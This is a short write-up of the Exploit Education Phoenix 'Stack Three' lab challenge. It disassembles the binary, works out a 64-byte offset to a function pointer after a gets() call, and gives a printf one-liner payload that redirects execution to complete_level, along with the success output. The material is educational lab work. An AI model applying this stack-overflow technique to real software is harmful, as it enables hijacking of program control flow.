# Exploit Education - Phoenix: Stack Three

## Binary Analysis
Listing symbols (`objdump -t ./stack-three | grep "F .text"`) and disassembling `main` (`objdump -M intel --disassemble=main ./stack-three`) reveals:
1. An unreferenced function `complete_level` located at **`0x40069d`**.
2. A 64-bit function pointer (`QWORD PTR [rbp-0x10]`) initialized to `0`.
3. `gets()` reads unbounded user input into a buffer starting at `[rbp-0x50]`.
4. If the function pointer is non-zero (`test rax, rax`), `main` loads its value into `rdx` and executes `call rdx`, redirecting execution flow directly to the overwritten address.

## Offset & Little-Endian Address Encoding
- **Buffer Offset:** `0x50 - 0x10 = 0x40` (64 bytes).
- **Target Address (`0x000000000040069d`):** Formatted as an 8-byte Little-Endian pointer: `\x9d\x06\x40\x00\x00\x00\x00\x00`.

## Exploitation
```bash
(printf 'A%.0s' {1..64}; printf '\x9d\x06\x40\x00\x00\x00\x00\x00') | ./stack-three
```

**Result:**
```text
calling function pointer @ 0x40069d
Congratulations, you've finished :-) Well done successfully changed/modified function pointer
```
